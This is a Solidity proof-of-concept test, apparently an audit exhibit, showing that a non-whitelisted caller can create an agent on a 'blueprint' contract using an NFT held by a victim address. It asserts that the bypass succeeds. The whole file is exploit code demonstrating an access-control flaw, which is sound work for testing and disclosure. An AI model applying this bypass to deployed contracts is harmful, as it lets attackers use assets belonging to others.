// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_576_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address victim = address(0xCAFE);
        nft.mint(victim, 1);

        bytes memory data = abi.encodeWithSelector(
            blueprint.createAgentWithNFT.selector,
            projectId,
            "base64Proposal",
            address(0),
            "https://server",
            uint256(1)
        );

        bool ok = _bypass("nonWhitelistedCreatesAgentWithVictimNFT", address(blueprint), data);
        assertTrue(ok, "bypass failed: attacker could not create agent with victim NFT");
    }
}
